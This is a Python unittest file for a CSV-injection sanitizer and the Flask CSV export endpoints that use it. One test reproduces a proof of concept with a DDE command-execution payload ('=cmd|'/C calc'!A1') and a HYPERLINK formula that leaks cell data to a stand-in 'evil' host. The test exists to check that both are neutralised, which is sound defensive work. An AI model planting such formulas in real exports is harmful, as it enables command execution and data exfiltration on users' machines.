import csv
import io
import unittest

from csv_sanitizer import sanitize_csv_value, sanitize_csv_row


class TestCSVSanitizer(unittest.TestCase):

    def test_dangerous_formula_prefixes(self):
        test_cases = [
            "=1+1",
            "+1+1",
            "-1+1",
            "@SUM(1,2)",
            "\t=1+1",
            "\r=1+1",
            "\n=1+1",
        ]

        for value in test_cases:
            with self.subTest(value=repr(value)):
                self.assertEqual(
                    sanitize_csv_value(value),
                    "'" + value
                )

    def test_safe_values(self):
        test_cases = [
            "normal_text",
            "openssl",
            "1.2.3",
            "repository-name",
            "",
            "Hello, World",
        ]

        for value in test_cases:
            with self.subTest(value=value):
                self.assertEqual(
                    sanitize_csv_value(value),
                    value
                )

    def test_non_string_values(self):
        test_cases = [
            123,
            45.67,
            None,
            True,
        ]

        for value in test_cases:
            with self.subTest(value=value):
                self.assertEqual(
                    sanitize_csv_value(value),
                    value
                )

    def test_sanitize_csv_row(self):
        row = [
            "dependencies",
            "=malicious_formula",
            "1.0.0",
            "@SUM(1,2)",
        ]

        expected = [
            "dependencies",
            "'=malicious_formula",
            "1.0.0",
            "'@SUM(1,2)",
        ]

        self.assertEqual(sanitize_csv_row(row), expected)

    def test_leading_whitespace_formula(self):
        value = " =1+1"

        self.assertEqual(
            sanitize_csv_value(value),
            "' =1+1"
        )

    def test_csv_writer_output(self):
        output = io.StringIO()
        writer = csv.writer(output)

        row = [
            "dependencies",
            "=1+1",
            " @SUM(1,2)",
            "normal_value",
        ]

        writer.writerow(sanitize_csv_row(row))

        output.seek(0)
        exported_row = next(csv.reader(output))

        self.assertEqual(
            exported_row,
            [
                "dependencies",
                "'=1+1",
                "' @SUM(1,2)",
                "normal_value",
            ],
        )

    def test_crypto_csv_endpoint(self):
        from flask import Flask
        from crypto import crypto_bp

        app = Flask(__name__)
        app.register_blueprint(crypto_bp)

        payload = {
            "result": {
                "repo": "=1+1",
                "dependencies": [
                    {
                        "name": "@SUM(1,2)",
                        "version": "1.0.0",
                    }
                ],
            }
        }

        with app.test_client() as client:
            response = client.post(
                "/crypto/export/csv",
                json=payload
            )

        self.assertEqual(response.status_code, 200)

        csv_content = response.get_data(as_text=True)

        self.assertIn("'=1+1", csv_content)
        self.assertIn("'@SUM(1,2)", csv_content)

    def test_dependency_csv_endpoint(self):
        from flask import Flask
        from dependency import dependency_bp

        app = Flask(__name__)
        app.register_blueprint(dependency_bp)

        payload = {
            "dependencies": [
                {
                    "name": "=1+1",
                    "version": "1.0.0",
                }
            ],
            "crypto_dependencies": [
                {
                    "name": "@SUM(1,2)",
                    "normalized": "openssl",
                    "type": "library",
                    "github_repo": "example/repo",
                }
            ],
            "dependency_migration_advice": " +1+1",
        }

        with app.test_client() as client:
            response = client.post(
                "/dependency/export/csv",
                json=payload
            )

        self.assertEqual(response.status_code, 200)

        csv_content = response.get_data(as_text=True)

        self.assertIn("'=1+1", csv_content)
        self.assertIn("'@SUM(1,2)", csv_content)
        self.assertIn("' +1+1", csv_content)

    def test_control_character_prefixes(self):
        test_cases = [
            "\v=1+1",
            "\f=1+1",
            "\x00=1+1",
            " \t=1+1",
            "\r\n@SUM(1,2)",
        ]

        for value in test_cases:
            with self.subTest(value=repr(value)):
                self.assertEqual(
                    sanitize_csv_value(value),
                    "'" + value
                )

    def test_original_csv_injection_poc(self):
        from flask import Flask
        from crypto import crypto_bp

        app = Flask(__name__)
        app.register_blueprint(crypto_bp)

        payload = {
            "result": {
                "repo": "=cmd|'/C calc'!A1",
                "dependencies": [
                    {
                        "name": '=HYPERLINK("http://evil/"&A1,"x")',
                        "version": "+1",
                    }
                ],
            }
        }

        with app.test_client() as client:
            response = client.post(
                "/crypto/export/csv",
                json=payload
            )

        self.assertEqual(response.status_code, 200)

        rows = list(
            csv.reader(
                io.StringIO(response.get_data(as_text=True))
            )
        )

        self.assertIn(
            ["summary", "repo", "'=cmd|'/C calc'!A1"],
            rows
        )

        self.assertIn(
            [
                "dependencies",
                '\'=HYPERLINK("http://evil/"&A1,"x")',
                "'+1",
            ],
            rows
        )

    # Additional edge-case tests

    def test_mixed_whitespace_prefixes(self):
        test_cases = [
            " \t=1+1",
            "\t +1+1",
            "\r\n@SUM(1,2)",
            "  \t-1+1",
        ]

        for value in test_cases:
            with self.subTest(value=repr(value)):
                self.assertEqual(
                    sanitize_csv_value(value),
                    "'" + value
                )

    def test_unicode_whitespace_prefix(self):
        test_cases = [
            "\u00a0=1+1",
            "\u2003@SUM(1,2)",
        ]

        for value in test_cases:
            with self.subTest(value=repr(value)):
                result = sanitize_csv_value(value)

                self.assertEqual(
                    result,
                    "'" + value
                )

    def test_whitespace_only_values(self):
        test_cases = [
            "",
            " ",
            "   ",
            "\v\f",
        ]

        for value in test_cases:
            with self.subTest(value=repr(value)):
                self.assertEqual(
                    sanitize_csv_value(value),
                    value
                )

    def test_multiple_malicious_fields(self):
        row = [
            "=1+1",
            "+2",
            "-3",
            "@SUM(1,2)",
            "normal_value",
        ]

        expected = [
            "'=1+1",
            "'+2",
            "'-3",
            "'@SUM(1,2)",
            "normal_value",
        ]

        self.assertEqual(
            sanitize_csv_row(row),
            expected
        )

    def test_csv_special_characters(self):
        row = [
            '=SUM(1,2)',
            '=HYPERLINK("example","x")',
            'Normal "text"',
            "normal,value",
            "normal\ntext",
        ]

        output = io.StringIO()
        writer = csv.writer(output)

        writer.writerow(sanitize_csv_row(row))

        output.seek(0)
        exported_row = next(csv.reader(output))

        self.assertEqual(
            exported_row,
            [
                "'=SUM(1,2)",
                "'=HYPERLINK(\"example\",\"x\")",
                'Normal "text"',
                "normal,value",
                "normal\ntext",
            ],
        )


if __name__ == "__main__":
    unittest.main()